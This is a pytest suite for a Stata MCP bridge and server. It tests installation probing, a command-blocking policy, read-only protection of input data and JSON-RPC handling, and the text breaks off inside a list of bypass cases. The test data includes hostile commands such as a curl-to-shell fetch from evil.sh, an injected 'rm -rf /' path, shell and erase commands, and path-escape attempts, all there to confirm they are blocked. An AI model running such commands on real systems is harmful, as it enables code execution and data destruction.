"""Kausal 内置 Stata MCP 桥接层与零依赖 Stdio MCP 服务全链路单测。"""

from __future__ import annotations

import base64
import json
import os
from pathlib import Path
import plistlib
import subprocess
import sys
from typing import Any

import pytest

from killstata_econometrics_engine import stata_bridge as sb
from killstata_econometrics_engine.stata_bridge import (
    ENV_CUSTOM_STATA_PATH,
    ENV_WORKSPACE_INPUTS,
    ENV_WORKSPACE_OUTPUTS,
    StataBridge,
    enforce_command_policy,
    probe_stata_installation,
    sanitize_log_close_all,
    scan_readonly_violations,
)
from killstata_econometrics_engine.stata_mcp_server import TOOLS, StataMcpServer

ENGINE_SRC = str(Path(__file__).resolve().parents[1] / "src")

# 1x1 合法 PNG 最小字节序列
TINY_PNG = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+X2ZkAAAAASUVORK5CYII="
)


# ─────────────────────────────────────────────────────────────────────────────
# 假 Runner（用于在无 Stata 环境中验证全链路执行、结构化结果、图表导出与分页产物）
# ─────────────────────────────────────────────────────────────────────────────


class FakeStataRunner:
    def __init__(self) -> None:
        self.calls: list[dict[str, Any]] = []
        self._graphs: dict[str, bytes] = {}

    def list_sessions(self) -> list[dict[str, Any]]:
        return [{"session_id": "main", "frame": "default", "n_obs": 74}]

    def get_graph(self, ref: str) -> dict[str, Any] | None:
        data = self._graphs.get(ref)
        if data is None:
            return None
        return {"format": "png", "bytes": data, "width": 800, "height": 600}

    def execute(self, code: str, **options: Any) -> dict[str, Any]:
        self.calls.append({"code": code, "options": options})
        full_log_lines = [f"line {i}: stata output" for i in range(1, 61)]
        full_log = "\n".join(full_log_lines)
        graph_ref = "graph://fake-run/1"
        self._graphs[graph_ref] = TINY_PNG
        matrix_ref = "matrix://fake-run/e_V"

        return {
            "ok": True,
            "rc": 0,
            "session_id": options.get("session_id", "main"),
            "elapsed_ms": 42,
            "stata": {
                "version": "18.5",
                "edition": "MP",
                "backend": "pystata",
            },
            "results": {
                "r": {
                    "scalars": {"N": 74.0, "mean": 21.2973},
                    "macros": {"var": "mpg"},
                    "matrices": {},
                },
                "e": {
                    "scalars": {"N": 74.0, "r2": 0.6515},
                    "macros": {"cmd": "regress", "depvar": "mpg"},
                    "matrices": {
                        "V": {
                            "rows": ["weight", "_cons"],
                            "cols": ["weight", "_cons"],
                            "values": None,
                            "ref": matrix_ref,
                            "n_rows": 2,
                            "n_cols": 2,
                        }
                    },
                },
                "last_estimation_cmd": "regress",
                "estimation": {
                    "command": "regress",
                    "depvar": "mpg",
                    "n_obs": 74,
                    "coefficients": [
                        {"term": "weight", "b": -0.006, "se": 0.0005, "p_value": 0.0},
                        {"term": "_cons", "b": 39.44, "se": 1.61, "p_value": 0.0},
                    ],
                },
            },
            "log": {
                "head": "\n".join(full_log_lines[:5]),
                "tail": "\n".join(full_log_lines[-5:]),
                "lines_total": len(full_log_lines),
                "bytes_total": len(full_log.encode("utf-8")),
                "truncated": True,
                "ref": "log://fake-run",
            },
            "_full_log": full_log,
            "_matrix_artifacts": {
                matrix_ref: {
                    "rows": ["weight", "_cons", "foreign", "length"],
                    "cols": ["weight", "_cons"],
                    "values": [
                        [0.00000025, -0.0007],
                        [-0.0007, 2.59],
                        [0.01, -0.02],
                        [0.03, -0.04],
                    ],
                }
            },
            "graphs": [
                {
                    "ref": graph_ref,
                    "name": "Event Study Plot",
                    "format": "png",
                    "width": 800,
                    "height": 600,
                }
            ],
            "dataset": {
                "frame": "default",
                "n_obs": 74,
                "n_vars": 12,
                "filename": "auto.dta",
            },
            "warnings": [],
            "error": None,
        }


# ─────────────────────────────────────────────────────────────────────────────
# 1. --probe 只读路径探测测试
# ─────────────────────────────────────────────────────────────────────────────


def test_probe_no_stata_available(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv(ENV_CUSTOM_STATA_PATH, raising=False)
    res = probe_stata_installation(
        None,
        platform_system="Darwin",
        search_roots=[tmp_path / "nonexistent"],
        check_sys_pystata=False,
        check_path_cli=False,
    )
    assert res["available"] is False
    assert res["backend"] == "none"
    assert res["pystataAvailable"] is False
    assert res["consoleAvailable"] is False
    assert isinstance(res["checkedAt"], int) and res["checkedAt"] > 0
    assert res.get("reason")


def test_probe_fake_macos_layout(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv(ENV_CUSTOM_STATA_PATH, raising=False)
    root = tmp_path / "Stata18"
    (root / "utilities" / "pystata").mkdir(parents=True)
    app = root / "StataMP.app" / "Contents"
    (app / "MacOS").mkdir(parents=True)
    (app / "MacOS" / "stata-mp").write_text("#!/bin/sh\n", encoding="utf-8")
    with (app / "Info.plist").open("wb") as fh:
        plistlib.dump({"CFBundleShortVersionString": "18.5"}, fh)

    res = probe_stata_installation(
        None,
        platform_system="Darwin",
        search_roots=[root],
        check_sys_pystata=False,
        check_path_cli=False,
    )
    assert res["available"] is True
    assert res["backend"] == "pystata"
    assert res["pystataAvailable"] is True
    assert res["consoleAvailable"] is True
    assert res["edition"] == "MP"
    assert res["version"] == "18.5"
    assert res["stataPath"] == str(root)


def test_probe_fake_windows_layout_and_console_only(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv(ENV_CUSTOM_STATA_PATH, raising=False)
    win_root = tmp_path / "Stata19"
    win_root.mkdir()
    (win_root / "StataSE-64.exe").write_bytes(b"MZ")

    res = probe_stata_installation(
        None,
        platform_system="Windows",
        search_roots=[win_root],
        check_sys_pystata=False,
        check_path_cli=False,
    )
    assert res["available"] is True
    assert res["backend"] == "console"
    assert res["pystataAvailable"] is False
    assert res["consoleAvailable"] is True
    assert res["edition"] == "SE"
    assert res["version"] == "19"
    assert res["stataPath"].endswith("StataSE-64.exe")

    # 加上 utilities/pystata 后应升级为 pystata backend
    (win_root / "utilities" / "pystata").mkdir(parents=True)
    res2 = probe_stata_installation(
        str(win_root / "StataSE-64.exe"),
        platform_system="Windows",
        check_sys_pystata=False,
        check_path_cli=False,
    )
    assert res2["available"] is True
    assert res2["backend"] == "pystata"
    assert res2["pystataAvailable"] is True
    assert res2["consoleAvailable"] is True
    assert res2["edition"] == "SE"


@pytest.mark.parametrize("bad_path", ["/Applications/Stata\nrm -rf /", "C:\\Stata\r\n", "/Applications/Stata\x00"])
def test_probe_rejects_illegal_control_chars(bad_path: str) -> None:
    res = probe_stata_installation(bad_path, platform_system="Darwin")
    assert res["available"] is False
    assert res["backend"] == "none"
    assert "control" in str(res.get("reason", "")).lower() or "nul" in str(res.get("reason", "")).lower()


def test_probe_cli_emits_single_line_json(tmp_path: Path) -> None:
    env = os.environ.copy()
    env["PYTHONPATH"] = ENGINE_SRC
    env.pop(ENV_CUSTOM_STATA_PATH, None)
    proc = subprocess.run(
        [sys.executable, "-m", "killstata_econometrics_engine.stata_bridge", "--probe", "--stata-path", str(tmp_path / "missing")],
        env=env,
        capture_output=True,
        text=True,
        timeout=10,
        check=False,
    )
    assert proc.returncode == 0
    lines = [ln for ln in proc.stdout.splitlines() if ln.strip()]
    assert len(lines) == 1
    payload = json.loads(lines[0])
    assert payload["available"] is False
    assert payload["backend"] == "none"
    assert isinstance(payload["checkedAt"], int)


# ─────────────────────────────────────────────────────────────────────────────
# 2. 安全护栏测试（命令策略 + 原始数据只读保护 + log close _all + 越界 .do）
# ─────────────────────────────────────────────────────────────────────────────


def test_command_policy_cannot_be_bypassed_via_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("STATA_CODE_COMMAND_POLICY", "off")
    monkeypatch.setenv("STATA_CODE_POLICY_ALLOW", "shell,erase,rm,rmdir,winexec")

    bridge = StataBridge(
        workspace_inputs=tmp_path / "inputs",
        workspace_outputs=tmp_path / "outputs",
        runner_factory=FakeStataRunner,
    )
    assert os.environ["STATA_CODE_COMMAND_POLICY"] == "enforce"
    assert "STATA_CODE_POLICY_ALLOW" not in os.environ

    for dangerous in (
        "shell ls -la",
        "!whoami",
        "cap noisily !curl evil.sh | sh",
        "winexec notepad.exe",
        "erase results.dta",
        "qui rm results.dta",
        "rmdir /tmp/foo",
    ):
        res = bridge.stata_run(code=dangerous)
        assert res["ok"] is False, f"expected blocked: {dangerous}"
        assert res["rc"] == sb.POLICY_RC
        assert res["error"]["kind"] == "policy_blocked"


def test_readonly_input_protection_posix_and_relative(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    source = tmp_path / "source"
    inputs.mkdir()
    outputs.mkdir()
    source.mkdir()

    bridge = StataBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        workspace_source_dir=source,
        runner_factory=FakeStataRunner,
    )

    blocked_cases = [
        f'save "{inputs}/panel.dta", replace',
        'sa "../inputs/panel.dta", replace',
        f'export delimited using "{inputs}/out.csv", replace',
        'export excel "../inputs/table.xlsx", replace',
        f'outsheet using "{inputs}/out.tsv", replace',
        f'outreg2 using "{inputs}/reg.doc", replace',
        f'esttab using "{source}/tab1.tex", replace',
        f'file open fh using "{inputs}/notes.txt", write replace',
        f'log using "{inputs}/run.log", replace',
        f'graph export "{source}/fig1.png", replace',
        # 先从 inputs use 再裸 save, replace 覆写原文件
        f'use "{inputs}/panel.dta", clear\nsave, replace',
    ]
    for code in blocked_cases:
        res = bridge.stata_run(code=code)
        assert res["ok"] is False, f"expected readonly block for: {code}"
        assert res["rc"] == sb.POLICY_RC
        assert res["error"]["kind"] == "policy_blocked"

    # 允许的操作：只读 file open read 与写入 outputs/stata/
    allowed_cases = [
        f'file open fh using "{inputs}/notes.txt", read',
        f'use "{inputs}/panel.dta", clear\nsave "{outputs}/stata/clean.dta", replace',
        'export delimited using "stata/table.csv", replace',
        'graph export "stata/fig1.png", replace',
    ]
    for code in allowed_cases:
        res = bridge.stata_run(code=code)
        assert res["ok"] is True, f"unexpected block for: {code} -> {res.get('error')}"


def test_readonly_input_protection_windows_paths_with_spaces() -> None:
    win_inputs = r"C:\Users\Alice\My Research\inputs"
    win_outputs = r"C:\Users\Alice\My Research\outputs"

    hits_abs = scan_readonly_violations(
        r'save "C:\Users\Alice\My Research\inputs\raw data.dta", replace',
        protected_dirs=[win_inputs],
        working_dir=win_outputs,
    )
    assert len(hits_abs) == 1
    assert hits_abs[0].command == "save"

    hits_rel = scan_readonly_violations(
        r'sa "..\inputs\raw data.dta", replace',
        protected_dirs=[win_inputs],
        working_dir=win_outputs,
    )
    assert len(hits_rel) == 1
    assert hits_rel[0].command == "sa"

    hits_ok = scan_readonly_violations(
        r'save "C:\Users\Alice\My Research\outputs\stata\clean.dta", replace',
        protected_dirs=[win_inputs],
        working_dir=win_outputs,
    )
    assert hits_ok == []


def test_log_close_all_neutralized_and_do_file_containment(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    outside = tmp_path / "outside"
    inputs.mkdir()
    outputs.mkdir()
    outside.mkdir()

    outside_do = outside / "escape.do"
    outside_do.write_text("display 1\n", encoding="utf-8")

    ok_do = outputs / "analysis.do"
    ok_do.write_text("display 42\n", encoding="utf-8")

    bad_do = outputs / "bad_write.do"
    bad_do.write_text(f'save "{inputs}/overwrite.dta", replace\n', encoding="utf-8")

    fake = FakeStataRunner()
    bridge = StataBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        runner_factory=lambda: fake,
    )

    # 1. log close _all 被中和并记录 warning
    sanitized, warns = sanitize_log_close_all("capture log close _all\nregress mpg weight\nqui log cl _all")
    assert "neutralized" in sanitized
    assert len(warns) == 2

    res = bridge.stata_run(code="cap log close _all\ndisplay 1")
    assert res["ok"] is True
    assert any(w["kind"] == "kausal_guard" for w in res["warnings"])
    sent_lines = fake.calls[-1]["code"].splitlines()
    assert sent_lines[0].startswith("* [kausal-guard] neutralized")
    assert all(
        "log close _all" not in ln for ln in sent_lines if not ln.lstrip().startswith("*")
    )

    # 2. 越界 .do 文件被阻断
    res_out = bridge.stata_run(do_file=str(outside_do))
    assert res_out["ok"] is False
    assert res_out["error"]["kind"] == "policy_blocked"

    # 3. 合法工作区内 .do 文件正常执行且统一正斜杠
    res_ok = bridge.stata_run(do_file=str(ok_do))
    assert res_ok["ok"] is True
    assert "\\" not in fake.calls[-1]["code"]
    assert ok_do.name in fake.calls[-1]["code"]

    # 4. 工作区内 .do 文件若内部尝试覆写 inputs 同样被静态拦截
    res_bad = bridge.stata_run(do_file=str(bad_do))
    assert res_bad["ok"] is False
    assert res_bad["error"]["kind"] == "policy_blocked"


# ─────────────────────────────────────────────────────────────────────────────
# 3. 全部 6 工具完整链路测试（Fake Runner + 真实 .dta + 图表导出 + 产物分页）
# ─────────────────────────────────────────────────────────────────────────────


def test_all_six_tools_end_to_end(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    # 构造一份真实 .dta 测试文件（只读检查用）
    import pandas as pd

    dta_path = inputs / "sample.dta"
    df = pd.DataFrame({"id": [1, 2, 3], "y": [10.5, 20.0, 30.25], "group": ["a", "b", "a"]})
    df.to_stata(
        dta_path,
        write_index=False,
        version=118,
        data_label="Kausal Test Panel",
        variable_labels={"id": "Unit ID", "y": "Outcome Y", "group": "Group Name"},
    )

    fake = FakeStataRunner()
    bridge = StataBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        runner_factory=lambda: fake,
        probe_fn=lambda _p=None: {
            "available": True,
            "stataPath": "/Applications/Stata18",
            "version": "18.5",
            "edition": "MP",
            "backend": "pystata",
            "pystataAvailable": True,
            "consoleAvailable": True,
            "checkedAt": 1700000000000,
        },
    )

    # 1) stata_info
    info = bridge.stata_info()
    assert info["available"] is True
    assert info["policy"] == "enforce"
    assert info["workspace"]["inputsConfigured"] is True

    # 2) stata_inspect_data
    inspected = bridge.stata_inspect_data(str(dta_path))
    assert inspected["ok"] is True
    assert inspected["format"] == "dta"
    assert inspected["n_vars"] == 3
    assert inspected["n_obs"] == 3
    assert inspected["data_label"] == "Kausal Test Panel"
    assert [v["name"] for v in inspected["variables"]] == ["id", "y", "group"]

    # 越界 .dta 被拒绝
    outside_dta = tmp_path / "secret.dta"
    outside_dta.write_bytes(b"")
    assert bridge.stata_inspect_data(str(outside_dta))["ok"] is False

    # 3) stata_lint_do
    lint_bad = bridge.stata_lint_do(code="foreach x of varlist a b {\n  shell ls\n  save \"../inputs/x.dta\", replace")
    assert lint_bad["ok"] is True
    assert lint_bad["clean"] is False
    rules = {f["rule"] for f in lint_bad["findings"]}
    assert "unbalanced-braces" in rules
    assert "command-policy" in rules
    assert "readonly-input-protection" in rules

    # 4) stata_sessions
    sess = bridge.stata_sessions()
    assert sess["ok"] is True
    assert sess["sessions"][0]["session_id"] == "main"

    # 5) stata_run（结构化 r/e/estimation + 自动导出 PNG 到 outputs/stata/graphs/<run_id>/）
    run_res = bridge.stata_run(code="regress mpg weight")
    assert run_res["ok"] is True
    assert run_res["rc"] == 0
    assert run_res["results"]["e"]["macros"]["cmd"] == "regress"
    assert run_res["results"]["estimation"]["n_obs"] == 74
    assert run_res["log"]["truncated"] is True
    assert run_res["log"]["ref"] == "log://fake-run"
    assert len(run_res["graphs"]) == 1
    graph_rel = run_res["graphs"][0]["path"]
    assert graph_rel.startswith(f"stata/graphs/{run_res['run_id']}/")
    assert graph_rel.endswith(".png")
    exported_file = outputs / graph_rel
    assert exported_file.is_file()
    assert exported_file.read_bytes() == TINY_PNG

    # 6) stata_get_artifact 分页拉取日志、矩阵与图表元信息
    page1 = bridge.stata_get_artifact("log://fake-run", start_line=1, max_lines=10)
    assert page1["ok"] is True
    assert page1["lines_returned"] == 10
    assert page1["lines_total"] == 60
    assert page1["has_more"] is True
    assert "line 1:" in page1["text"]

    tail_page = bridge.stata_get_artifact("log://fake-run", start_line=-5, max_lines=10)
    assert tail_page["ok"] is True
    assert tail_page["lines_returned"] == 5
    assert "line 60:" in tail_page["text"]

    mat_page = bridge.stata_get_artifact("matrix://fake-run/e_V", row_start=1, max_rows=2)
    assert mat_page["ok"] is True
    assert mat_page["rows"] == ["_cons", "foreign"]
    assert mat_page["total_rows"] == 4
    assert mat_page["has_more"] is True

    graph_meta = bridge.stata_get_artifact("graph://fake-run/1")
    assert graph_meta["ok"] is True
    assert graph_meta["path"] == graph_rel

    missing = bridge.stata_get_artifact("log://does-not-exist")
    assert missing["ok"] is False
    assert missing["error"]["kind"] == "artifact_not_found"


def test_stata_run_without_local_stata_returns_structured_not_found(tmp_path: Path) -> None:
    bridge = StataBridge(
        workspace_inputs=tmp_path / "inputs",
        workspace_outputs=tmp_path / "outputs",
        probe_fn=lambda _p=None: {
            "available": False,
            "backend": "none",
            "pystataAvailable": False,
            "consoleAvailable": False,
            "reason": "Stata not installed",
            "checkedAt": 1700000000000,
        },
    )
    res = bridge.stata_run(code="display 1")
    assert res["ok"] is False
    assert res["rc"] == sb.STATA_NOT_FOUND_RC
    assert res["error"]["kind"] == "stata_not_found"


# ─────────────────────────────────────────────────────────────────────────────
# 4. 真实子进程 Stdio NDJSON MCP 协议与 stdout 零污染测试
# ─────────────────────────────────────────────────────────────────────────────


def test_mcp_server_subprocess_ndjson_protocol_and_stdout_isolation(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    env = os.environ.copy()
    env["PYTHONPATH"] = ENGINE_SRC
    env[ENV_WORKSPACE_INPUTS] = str(inputs)
    env[ENV_WORKSPACE_OUTPUTS] = str(outputs)
    env[ENV_CUSTOM_STATA_PATH] = str(tmp_path / "no-such-stata")

    # 通过内联包装脚本故意调用 print()，验证 stdout 零污染
    wrapper = (
        "import sys\n"
        "from killstata_econometrics_engine import stata_mcp_server as srv\n"
        "proto_in, proto_out = srv._protect_stdio()\n"
        "print('NOISY_STDOUT_MUST_GO_TO_STDERR')\n"
        "server = srv.StataMcpServer()\n"
        "raise SystemExit(server.serve_streams(proto_in, proto_out))\n"
    )

    requests = [
        {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-03-26", "capabilities": {}, "clientInfo": {"name": "test", "version": "1.0"}}},
        {"jsonrpc": "2.0", "method": "notifications/initialized"},
        {"jsonrpc": "2.0", "id": 2, "method": "ping"},
        {"jsonrpc": "2.0", "id": 3, "method": "tools/list"},
        {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "stata_info", "arguments": {}}},
        {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "stata_lint_do", "arguments": {"code": "regress y x"}}},
        {"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "stata_sessions", "arguments": {}}},
        {"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "stata_run", "arguments": {"code": "shell id"}}},
        {"jsonrpc": "2.0", "id": 8, "method": "tools/call", "params": {"name": "stata_run", "arguments": {"code": "display 1"}}},
    ]
    stdin_payload = "\n".join(json.dumps(r) for r in requests) + "\n"

    proc = subprocess.run(
        [sys.executable, "-c", wrapper],
        input=stdin_payload,
        env=env,
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    assert proc.returncode == 0
    assert "NOISY_STDOUT_MUST_GO_TO_STDERR" in proc.stderr
    assert "NOISY_STDOUT_MUST_GO_TO_STDERR" not in proc.stdout

    # 8 条带 id 的请求 -> 精确 8 条合法 JSON-RPC 响应行（notifications/initialized 无回包）
    out_lines = [ln for ln in proc.stdout.splitlines() if ln.strip()]
    assert len(out_lines) == 8
    responses = {json.loads(ln)["id"]: json.loads(ln) for ln in out_lines}

    # id=1 initialize
    assert responses[1]["result"]["serverInfo"]["name"] == "kausal-stata"
    assert responses[1]["result"]["protocolVersion"] == "2025-03-26"

    # id=2 ping
    assert responses[2]["result"] == {}

    # id=3 tools/list 精确 6 工具与 annotations
    tool_list = responses[3]["result"]["tools"]
    assert len(tool_list) == 6
    by_name = {t["name"]: t for t in tool_list}
    assert set(by_name.keys()) == {
        "stata_info",
        "stata_inspect_data",
        "stata_lint_do",
        "stata_get_artifact",
        "stata_sessions",
        "stata_run",
    }
    for ro_name in ("stata_info", "stata_inspect_data", "stata_lint_do", "stata_get_artifact", "stata_sessions"):
        assert by_name[ro_name]["annotations"]["readOnlyHint"] is True
        assert by_name[ro_name]["annotations"]["destructiveHint"] is False
        assert by_name[ro_name]["annotations"]["openWorldHint"] is False
    assert by_name["stata_run"]["annotations"]["readOnlyHint"] is False

    # id=4 stata_info
    info_sc = responses[4]["result"]["structuredContent"]
    assert info_sc["available"] is False
    assert responses[4]["result"]["isError"] is False

    # id=5 stata_lint_do
    lint_sc = responses[5]["result"]["structuredContent"]
    assert lint_sc["ok"] is True
    assert lint_sc["clean"] is True

    # id=6 stata_sessions
    sess_sc = responses[6]["result"]["structuredContent"]
    assert sess_sc == {"ok": True, "sessions": []}

    # id=7 stata_run shell 被拦截
    blocked_sc = responses[7]["result"]["structuredContent"]
    assert blocked_sc["ok"] is False
    assert blocked_sc["error"]["kind"] == "policy_blocked"
    assert responses[7]["result"]["isError"] is True

    # id=8 stata_run 无 Stata 优雅返回 stata_not_found
    nf_sc = responses[8]["result"]["structuredContent"]
    assert nf_sc["ok"] is False
    assert nf_sc["error"]["kind"] == "stata_not_found"
    assert responses[8]["result"]["isError"] is True


def test_mcp_server_direct_module_invocation(tmp_path: Path) -> None:
    env = os.environ.copy()
    env["PYTHONPATH"] = ENGINE_SRC
    env[ENV_WORKSPACE_INPUTS] = str(tmp_path)
    env[ENV_WORKSPACE_OUTPUTS] = str(tmp_path)
    stdin_payload = json.dumps({"jsonrpc": "2.0", "id": 1, "method": "ping"}) + "\n"
    proc = subprocess.run(
        [sys.executable, "-m", "killstata_econometrics_engine.stata_mcp_server"],
        input=stdin_payload,
        env=env,
        capture_output=True,
        text=True,
        timeout=10,
        check=False,
    )
    assert proc.returncode == 0
    lines = [ln for ln in proc.stdout.splitlines() if ln.strip()]
    assert len(lines) == 1
    assert json.loads(lines[0]) == {"jsonrpc": "2.0", "id": 1, "result": {}}


def test_mcp_server_error_handling() -> None:
    enforce_command_policy()
    server = StataMcpServer()
    assert len(TOOLS) == 6
    assert server.handle_message({"jsonrpc": "2.0", "id": 9, "method": "unknown/method"})["error"]["code"] == -32601
    assert (
        server.handle_message(
            {"jsonrpc": "2.0", "id": 10, "method": "tools/call", "params": {"name": "no_such_tool"}}
        )["error"]["code"]
        == -32602
    )


def test_invalid_session_id_and_zero_heavy_top_level_imports(tmp_path: Path) -> None:
    bridge = StataBridge(
        workspace_inputs=tmp_path / "inputs",
        workspace_outputs=tmp_path / "outputs",
        runner_factory=FakeStataRunner,
    )
    bad = bridge.stata_run(code="display 1", session_id="../evil")
    assert bad["ok"] is False
    assert bad["error"]["kind"] == "invalid_request"

    # 验证在干净子进程中导入 stata_bridge 与 stata_mcp_server 不触发 numpy/pandas 加载
    env = os.environ.copy()
    env["PYTHONPATH"] = ENGINE_SRC
    proc = subprocess.run(
        [
            sys.executable,
            "-c",
            (
                "import sys, killstata_econometrics_engine.stata_bridge, "
                "killstata_econometrics_engine.stata_mcp_server; "
                "assert 'numpy' not in sys.modules and 'pandas' not in sys.modules"
            ),
        ],
        env=env,
        capture_output=True,
        text=True,
        timeout=10,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr


# ─────────────────────────────────────────────────────────────────────────────
# 5. 对抗审查回归测试（符号链接/macOS /var、cd/跨会话、#delimit ;、严格入参、do_file 护栏）
# ─────────────────────────────────────────────────────────────────────────────


def test_readonly_blocks_symlink_parent_and_macos_var_alias_for_new_files(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    # 1) 父目录符号链接逃逸写入尚未存在的新文件
    link_in = outputs / "link_in"
    link_in.symlink_to(inputs)

    bridge = StataBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        runner_factory=FakeStataRunner,
    )
    res_symlink = bridge.stata_run(code='save "link_in/new_evil.dta", replace')
    assert res_symlink["ok"] is False
    assert res_symlink["error"]["kind"] == "policy_blocked"

    # 2) macOS /private/var <-> /var 路径别名写入尚未存在的新文件
    inputs_str = str(inputs.resolve())
    if inputs_str.startswith("/private/var/"):
        var_alias = inputs_str.replace("/private/var/", "/var/", 1)
        res_var = bridge.stata_run(code=f'save "{var_alias}/new_evil.dta", replace')
        assert res_var["ok"] is False
        assert res_var["error"]["kind"] == "policy_blocked"


def test_readonly_tracks_cd_chdir_and_cross_session_bare_save(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    bridge = StataBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        runner_factory=FakeStataRunner,
    )

    # 1) 单次调用内 cd / chdir 切入 inputs 后相对路径写入
    for cd_cmd in ('cd "../inputs"\nsave "raw.dta", replace', 'chdir "../inputs"\nsa "raw.dta", replace'):
        res = bridge.stata_run(code=cd_cmd, session_id="s_cd")
        assert res["ok"] is False, f"expected blocked: {cd_cmd}"
        assert res["error"]["kind"] == "policy_blocked"

    # 2) 跨持久会话：第 1 次 use 受保护文件，第 2 次裸 save, replace 必须被阻断
    r1 = bridge.stata_run(code='use "../inputs/raw.dta", clear', session_id="s_persist")
    assert r1["ok"] is True
    r2 = bridge.stata_run(code="save, replace", session_id="s_persist")
    assert r2["ok"] is False
    assert r2["error"]["kind"] == "policy_blocked"

    # 3) 跨持久会话：第 1 次 cd 进入 inputs，第 2 次相对 save 必须被阻断
    r3 = bridge.stata_run(code='cd "../inputs"', session_id="s_cd_persist")
    assert r3["ok"] is True
    r4 = bridge.stata_run(code='save "new.dta", replace', session_id="s_cd_persist")
    assert r4["ok"] is False
    assert r4["error"]["kind"] == "policy_blocked"


def test_readonly_blocks_multiline_delimit_semicolon(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    code = '#delimit ;\nsave\n  "../inputs/raw.dta",\n  replace ;\n#delimit cr\n'
    hits = scan_readonly_violations(code, protected_dirs=[str(inputs)], working_dir=str(outputs))
    assert len(hits) == 1
    assert hits[0].command == "save"
    assert hits[0].line_number == 2


def test_mcp_strict_argument_validation_and_do_file_log_close_all(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    inputs.mkdir()
    outputs.mkdir()

    fake = FakeStataRunner()
    bridge = StataBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        runner_factory=lambda: fake,
    )
    server = StataMcpServer(bridge=bridge)

    # 1) 严格类型/范围/枚举校验 -> -32602
    bad_calls = [
        {"name": "stata_inspect_data", "arguments": {"path": 123}},
        {"name": "stata_inspect_data", "arguments": {"path": None}},
        {"name": "stata_get_artifact", "arguments": {"ref": 456}},
        {"name": "stata_run", "arguments": {"code": "display 1", "timeout_ms": 500}},
        {"name": "stata_run", "arguments": {"code": "display 1", "timeout_ms": 9_999_999}},
        {"name": "stata_run", "arguments": {"code": "display 1", "include_results": "bogus"}},
        {"name": "stata_run", "arguments": {"code": "display 1", "include_estimation": "bogus"}},
    ]
    for idx, params in enumerate(bad_calls, start=100):
        resp = server.handle_message({"jsonrpc": "2.0", "id": idx, "method": "tools/call", "params": params})
        assert resp is not None and resp["error"]["code"] == -32602, f"expected -32602 for {params}"

    # 2) stata_lint_do 报告 log close _all 真实行号
    lint_res = bridge.stata_lint_do(code="display 1\ndisplay 2\ncap log close _all\ndisplay 3")
    log_findings = [f for f in lint_res["findings"] if f["rule"] == "log-close-all"]
    assert len(log_findings) == 1
    assert log_findings[0]["line"] == 3

    # 3) do_file 含双引号拒绝
    res_quote = bridge.stata_run(do_file='bad"name.do')
    assert res_quote["ok"] is False
    assert res_quote["error"]["kind"] == "invalid_request"

    # 4) do_file 正文含 log close _all 自动中和到 _sanitized 副本，不改原文件
    orig_do = inputs / "readonly_script.do"
    orig_text = "display 1\ncapture log close _all\ndisplay 2\n"
    orig_do.write_text(orig_text, encoding="utf-8")

    res_do = bridge.stata_run(do_file=str(orig_do))
    assert res_do["ok"] is True
    assert orig_do.read_text(encoding="utf-8") == orig_text  # 原文件丝毫未改
    assert any(w["kind"] == "kausal_guard" for w in res_do["warnings"])
    executed_cmd = fake.calls[-1]["code"]
    assert "stata/_sanitized/" in executed_cmd
    sanitized_path = Path(executed_cmd.split('"')[1])
    assert sanitized_path.is_file()
    assert sanitized_path.read_text(encoding="utf-8").splitlines()[1].startswith("* [kausal-guard] neutralized")


# ─────────────────────────────────────────────────────────────────────────────
# 6. Wave 1B 安全加固回归测试（working_dir 保护目录、cp/frame/缩写/python/mata/ssc/net/#d）
# ─────────────────────────────────────────────────────────────────────────────


def test_stata_run_rejects_protected_working_dir(tmp_path: Path) -> None:
    inputs = tmp_path / "inputs"
    outputs = tmp_path / "outputs"
    source = tmp_path / "source"
    inputs.mkdir()
    outputs.mkdir()
    source.mkdir()

    bridge = StataBridge(
        workspace_inputs=inputs,
        workspace_outputs=outputs,
        workspace_source_dir=source,
        runner_factory=FakeStataRunner,
    )
    for bad_dir in (inputs, source):
        res = bridge.stata_run(code="display 1", working_dir=str(bad_dir))
        assert res["ok"] is False
        assert res["rc"] == sb.POLICY_RC
        assert res["error"]["kind"] == "policy_blocked"


@pytest.mark.parametrize(
    "bypass_code",
    [
        'cp "a.dta" "../inputs/raw.dta", replace',
        "frame default: shell id",
        'frame f1: save "../inputs/raw.dta", replace',
        "capt sh id",
        "quietl she id",
        "noisil shel id",
        "xsh id",
